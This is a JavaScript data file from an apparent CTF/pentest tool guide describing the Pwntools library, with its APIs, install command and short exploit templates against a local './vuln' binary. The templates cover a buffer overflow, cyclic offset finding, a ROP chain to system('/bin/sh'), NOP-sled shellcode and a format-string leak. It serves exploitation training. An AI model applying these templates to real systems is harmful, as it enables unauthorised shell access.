// NullPath Tool — Pwntools (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'pwntools', name: 'Pwntools', category: ToolCategory.BINARY_EXPLOIT, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://docs.pwntools.com', github: 'https://github.com/Gallopsled/pwntools',
  attackPhases: [AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'Python CTF framework — automate binary exploitation with tubes, ELF parsing, and ROP.',
    longDescription: 'Pwntools is a Python library for binary exploitation and CTF challenges. It provides connection management (tubes), ELF file parsing, ROP chain building, shellcode generation, and process interaction. The de facto standard for writing exploit scripts in CTF competitions.',
    keyCapabilities: [
      'Process/remote connection management (tubes)', 'ELF binary parsing', 'ROP gadget chain builder',
      'Shellcode generation (shellcraft)', 'Pack/unpack utilities (p32, p64, u32, u64)', 'GDB integration',
      'Cyclic pattern generation', 'Architecture auto-detection',
    ],
  },
  installation: { methods: [{ platform: 'pip', command: 'pip3 install pwntools', notes: '' }], verifyCommand: 'python3 -c "import pwn; print(pwn.version)"', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Key APIs', items: [
      { flag: 'process()', name: 'Local Process', description: 'Interact with a local binary', difficulty: Difficulty.BEGINNER },
      { flag: 'remote()', name: 'Remote', description: 'Connect to remote service', difficulty: Difficulty.BEGINNER },
      { flag: 'ELF()', name: 'ELF Parser', description: 'Parse ELF binary — find functions, GOT, PLT', difficulty: Difficulty.BEGINNER },
      { flag: 'p32/p64', name: 'Pack', description: 'Pack address to bytes (little-endian)', difficulty: Difficulty.BEGINNER },
      { flag: 'u32/u64', name: 'Unpack', description: 'Unpack bytes to integer', difficulty: Difficulty.BEGINNER },
      { flag: 'ROP()', name: 'ROP Builder', description: 'Build ROP chains automatically', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'cyclic()', name: 'Pattern', description: 'Generate/find cyclic patterns for offset discovery', difficulty: Difficulty.BEGINNER },
      { flag: 'shellcraft', name: 'Shellcode', description: 'Generate shellcode: shellcraft.sh()', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Basic Buffer Overflow Script', command: 'from pwn import *\n\nio = process("./vuln")  # or remote("target", 1337)\n\noffset = 72\nret_addr = p64(0x401234)  # address of win function\n\npayload = b"A" * offset + ret_addr\nio.sendline(payload)\nio.interactive()', explanation: 'Standard buffer overflow exploit template. Find offset with cyclic(), then overwrite return address.' },
    { title: 'Find Offset with Cyclic', command: 'from pwn import *\nio = process("./vuln")\nio.sendline(cyclic(200))\nio.wait()\n# Check core dump:\n# cyclic_find(0x61616174)  # → offset', explanation: 'Generate a cyclic pattern, crash the binary, then find the exact offset.' },
  ],
  intermediateUsage: [
    { title: 'ROP Chain', command: 'from pwn import *\nelf = ELF("./vuln")\nrop = ROP(elf)\nrop.call("system", [next(elf.search(b"/bin/sh"))])\nprint(rop.dump())', explanation: 'Build ROP chains automatically. Pwntools finds gadgets and chains them.' },
    { title: 'Shellcode Exploit', command: 'from pwn import *\ncontext.arch = "amd64"\nshellcode = asm(shellcraft.sh())\nio = process("./vuln")\nio.sendline(b"\\x90" * 100 + shellcode)\nio.interactive()', explanation: 'Generate and inject shellcode with NOP sled.' },
    { title: 'Format String Exploit', command: 'from pwn import *\nio = process("./vuln")\n# Leak stack: \nio.sendline(b"%p " * 20)\nleak = io.recvline()\nprint(f"Stack leak: {leak}")', explanation: 'Automate format string exploitation for leaking addresses.' },
  ],
  commonMistakes: [
    { mistake: 'Not setting context.arch', why: 'Pwntools defaults may not match the target binary architecture.', fix: 'Set: context.arch = "amd64" or context.arch = "i386" at the top.' },
    { mistake: 'Forgetting to handle newlines', why: 'sendline() adds \\n. Some programs don\'t expect it.', fix: 'Use send() for raw data, sendline() when newline is needed.' },
    { mistake: 'Not using interactive()', why: 'Without interactive(), the shell drops immediately.', fix: 'Always end exploit with io.interactive() to interact with the shell.' },
  ],
  seeAlso: { tools: ['gdb-pwndbg', 'ghidra', 'radare2'], technologies: [], externalLinks: [{ name: 'Pwntools Docs', url: 'https://docs.pwntools.com' }] },
};
